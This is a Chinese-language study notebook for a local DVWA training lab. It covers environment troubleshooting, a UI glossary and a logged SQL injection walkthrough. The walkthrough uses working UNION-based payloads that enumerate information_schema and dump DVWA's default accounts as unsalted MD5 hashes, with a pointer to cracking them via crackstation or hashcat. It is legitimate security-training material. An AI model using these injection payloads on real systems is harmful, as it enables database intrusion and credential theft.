# DVWA（本地靶场）

> **它和「靶机」不是一类东西。**
> DVWA 是故意留洞的 Web 应用，用来**验证原理**：一个漏洞一个模块，low/medium/high 三档。
> 靶机（CengBox / DC-1）练的是**完整链路**：侦察 → 找入口 → 立足 → 提权。
> 两者都要，但别用 DVWA 的成绩冒充"我打穿了 N 台机器"。

## 元信息

| 项 | 内容 |
|---|---|
| 位置 | Kali 虚拟机，`http://dvwa.local:42001`（只允许 127.0.0.1 访问，从宿主机打会 403） |
| 部署方式 | **apt 包** `dvwa 2.5-0kali1`，不是 docker。装的是 nginx + php8.4-fpm 专用池 + mariadb |
| 用途 | 原理验证 + 绕过手法对比（low / medium / high） |
| 默认口令 | `admin` / `password`（DVWA 默认，不是你的密码，别记混） |
| 安全等级切换 | 左侧 `DVWA Security` → low / medium / high |
| 开始时间 | 2026-12-13 |
| 状态 | ✅ 已于 2026-12-13 23:40 由教练修复并验证（登录成功，库表已建） |

### 环境是怎么起来的（2026-12-13 排障记录）

| 现象 | 真实原因 | 怎么修的 |
|---|---|---|
| `curl http://dvwa.local:42001/` → `000` | 服务一个都没起：nginx、php8.4-fpm、mariadb 全是 inactive | `systemctl enable --now nginx php8.4-fpm mariadb` |
| docker 拉镜像超时 | **根本不需要 docker**，dvwa 是 apt 包；`registry-1.docker.io` 在你这网络下被墙（`000`），但 `ghcr.io` 通（`401`） | 不用 docker |
| 端口 42001 从哪来 | `/etc/dvwa/vhost/dvwa-nginx.conf`，包自带的 nginx vhost 就监听 42001，只 allow 127.0.0.1 | 软链到 `/etc/nginx/sites-enabled/` 即可 |
| 配好后 HTTP 502 | nginx 以 `www-data` 跑，php-fpm 的 socket 属 `_dvwa` 组，权限 660，www-data 进不去 | `usermod -aG _dvwa www-data` + 重启 nginx |
| 页面能开但没有表 | 只跑了 `create-database-dvwa` 建空库，初始化要走 `setup.php` | 访问 `/setup.php` 点 **Create / Reset Database**（已代跑） |

**一条命令验收**：

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://dvwa.local:42001/login.php   # 200 就是好的
```

以后环境出问题，按上表顺序查：服务 → vhost → socket 权限 → 数据库初始化。

---

## 零、界面中文对照（这版没有中文语言包）

Kali 的 apt 包把 `dvwa/locale/` 整个删掉了，上游也没提供 `.mo`，所以**界面切不了中文**。
但 SQLi 模块只有三个东西：输入框、Submit、回显。够了。

**顶部导航**

| 英文 | 中文 | 干什么的 |
|---|---|---|
| Home | 首页 | 回主页 |
| Instructions | 使用说明 | 安装/重置指引 |
| Setup | 初始化 | **第一次进来点这里建库** |
| DVWA Security | 安全等级 | low / medium / high / impossible，**打靶前先切 low** |
| PHP Info | PHP 信息 | 看环境，跟打靶无关 |
| About | 关于 | 版本信息 |
| Logout | 退出 | |

**模块（左侧菜单）**

| 目录名 | 界面名 | 中文 | 优先级 |
|---|---|---|---|
| `sqli` | SQL Injection | SQL 注入 | **现在打这个** |
| `sqli_blind` | SQL Injection (Blind) | SQL 盲注 | 下一个 |
| `brute` | Brute Force | 暴力破解 | W1–W2 |
| `exec` | Command Injection | 命令注入 | W2 |
| `fi` | File Inclusion | 文件包含 | W2 |
| `upload` | File Upload | 文件上传 | W2 |
| `xss_r` / `xss_s` / `xss_d` | XSS (Reflected / Stored / DOM) | 反射型 / 存储型 / DOM 型 XSS | W2 |
| `csrf` | CSRF | 跨站请求伪造 | W3 |
| `weak_id` | Weak Session IDs | 弱会话 ID | W3 |
| `csp` | CSP Bypass | CSP 绕过 | 有余力 |
| `javascript` | JavaScript Attacks | JS 攻击 | 有余力 |
| `authbypass` | Authorisation Bypass | 越权 | 有余力 |
| `open_redirect` | Open HTTP Redirect | 开放重定向 | 有余力 |
| `captcha` | Insecure CAPTCHA | 不安全验证码 | 暂时跳过 |
| `cryptography` | Cryptography | 加密 | 暂时跳过 |

**每个模块右侧那三个按钮才是真正值钱的东西**

| 按钮 | 用途 |
|---|---|
| View Source | 看四种安全等级的源码对比 —— **理解"为什么 low 能打、impossible 打不了"的唯一途径** |
| View Help | 原理说明 |
| Submit | 提交 |

**等级的含义**：low = 完全不防；medium = 弱过滤（能绕）；high = 强过滤（还能绕）；impossible = 正确实现（打不了，用来对照）。

---

## 进度（2026-12-14 00:25）

| 步骤 | 状态 | 结果 |
|---|---|---|
| 基线：输入 `1` | ✅ | `ID: 1 / First name: admin / Surname: admin` |
| 认识"空白页 = 500 语法错误" | ✅ | `1'`、`1' and 1=1` 都空白 |
| 引号闭合（`'1'='1` 或 `-- -`） | ✅ | `1' and 1=1-- -` → admin |
| 判列数 `order by` | ✅ | `order by 2` 正常，`order by 3` 空白 → 列数 = 2 |
| UNION 回显 `1' union select 1,database()` | ✅ | 库名 = `dvwa` |
| 版本 `1' union select 1,@@version-- -` | ✅ | `11.8.3-MariaDB-1+b1 from Debian` |
| 表名 `information_schema.tables` | ✅ | `users,guestbook` |
| 列名 `information_schema.columns` | ✅ | 见下方说明（第一次查多了 3 列） |
| 拉数据 `group_concat(user,0x3a,password)` | ✅ | 5 个账号的 MD5 全部拿到 |

### 2026-12-15 00:50 拉数据结果（第一条完整注入链完成）

**表名**：`users,guestbook`

**列名（第一次查的，多了 3 个）**：
```
USER,PASSWORD_ERRORS,PASSWORD_EXPIRATION_TIME,
user_id,first_name,last_name,user,password,avatar,last_login,failed_login
```
多出来的 `USER`、`PASSWORD_ERRORS`、`PASSWORD_EXPIRATION_TIME` 不是 DVWA 的列。
原因：查列名时**只限制了 `table_name='users'`，没限制 `table_schema=database()`**，
把其他库里同名表的列也合并进来了。正确写法：

```sql
1' union select 1,group_concat(column_name) from information_schema.columns
   where table_schema=database() and table_name='users'-- -
```

**账号密码（MD5 无盐）**：
```
admin:5f4dcc3b5aa765d61d8327deb882cf99
gordonb:e99a18c428cb38d5f260853678922e03
1337:8d3533d75ae2c3966d7e0d4fcc69216b
pablo:0d107d09f5bbe40cade3de5c71e9e9b7
smithy:5f4dcc3b5aa765d61d8327deb882cf99
```

值得注意的两点：
1. **admin 和 smithy 哈希相同**（都是 `password`）——两个账号共用同一个弱口令。
2. 这些是 **MD5 无盐**，可直接拿去碰撞库查（crackstation），或 `hashcat -m 0`。

### 还没做的（12-15）

```sql
-- 1. 确认列数（应该空白）
1' order by 3-- -

-- 2. 重跑列名，这次带上 table_schema 过滤（应该只剩 8 列）
1' union select 1,group_concat(column_name) from information_schema.columns
   where table_schema=database() and table_name='users'-- -

-- 3. PortSwigger Lab 1 重打（不属于 DVWA，是下一个验收）
```

`order by 3` 那条是唯一没验证过的：按源码 `SELECT first_name, last_name` 是 2 列，应该空白。


---

## 一、SQL 注入：用「证据三连」证明它存在

**这是 2026-12-13 考卷第 2 题不会做的那道，在 DVWA 上补回来。**

先去 `DVWA Security` 设成 **low**，进 `SQL Injection`。然后按顺序做，每步记下页面变化：

| # | 输入 | 你观察到什么 | 这一步在证明什么 |
|---|---|---|---|
| 1 | `1` | | 正常返回是什么样，先建立基准 |
| 2 | `1'` | | 单引号会不会报错（可能是语法错，**不能直接算注入**） |
| 3 | `1' AND '1'='1` | | 恒真：应该和 #1 一样 |
| 4 | `1' AND '1'='2` | | 恒假：应该和 #1 不同 |
| 5 | `1' ORDER BY 1-- -` → 递增 | | 找列数：到第几列开始报错 |
| 6 | `1' UNION SELECT 1,2-- -` | | 哪几个位置会回显到页面上 |

**过关标准**：不看任何 writeup，能自己把 #3 和 #4 的差异讲成一句话：
> "输入改变了 SQL 的语义，所以这不是报错，是注入。"

### 第一次实测（2026-12-13，结果和预期不一样，记下来）

![DVWA SQLi low 基线：输入 1 正常返回 admin](../assets/dvwa-sqli-low-baseline.png)

| # | 我输入的 | 实际看到 | 判断 |
|---|---|---|---|
| 1 | `1` | `ID: 1 / First name: admin / Surname: admin` | 基线，正常 |
| 2 | `1'` | **整页空白** | 语句坏了（不是我原以为的"疑似注入"） |
| 3 | `1' and 1=1` | **整页空白** | 同上，payload 本身有问题 |
| 4 | `1' and 1=2` | **整页空白** | 同上，两次都空白 = 没有差异 = 证明不了任何事 |

**错在哪**：漏了引号闭合。`1' and 1=1` 拼进去变成

```sql
SELECT first_name, last_name FROM users WHERE user_id = '1' and 1=1';
```

末尾多出一个单引号 → 语法错误。正确写法是**引号成对**或**注释掉尾部**：

```sql
1' and '1'='1        -- 合法，返回 admin
1' and '1'='2        -- 合法，返回空（页面正常但没有结果行）
1' and 1=1-- -       -- 合法，注释掉尾部，返回 admin
```

**为什么"没报错"**：`low.php` 里写的是 `mysqli_query(...) or die(mysqli_error(...))`，
但 PHP 8 的 mysqli 默认抛 `mysqli_sql_exception`，异常在 `or die` 之前就抛了 →
未捕获 → **HTTP 500 + 空白页**。报错被吞了，不是没报错。

**以后怎么判断**（这条比 payload 重要）：

| 现象 | 含义 |
|---|---|
| 整页空白（HTTP 500） | SQL 语法错误，语句根本没执行 |
| 页面正常但没有结果行（HTTP 200） | 语句执行了，只是命中 0 行 |
| 页面正常且有结果 | 语句执行了，命中 1 行 |

所以"证据"不是"有没有页面上出现 error"，而是**两次响应能不能区分**。先按 F12 看状态码，再看页面结构。

---

---

## 二、失败记录（比成功更值钱）

| 我试了什么 | 我以为会发生什么 | 实际发生了什么 | 事后看错在哪 |
|---|---|---|---|
| | | | |

---

## 三、本模块涉及的原理点

- [ ] 为什么单引号能改变语义（拼接 vs 参数化）
- [ ] UNION 的两个前置条件（列数相同、类型兼容）
- [ ] 注释符：`-- `（带空格）/ `#` / `/* */`

---

## 四、面试追问

1. **Q**：报了 500，你怎么判断这是注入而不是代码 bug？
   **A**：
2. **Q**：你怎么知道有几列？
   **A**：
3. **Q**：如果过滤了单引号，你还打得进去吗？
   **A**：
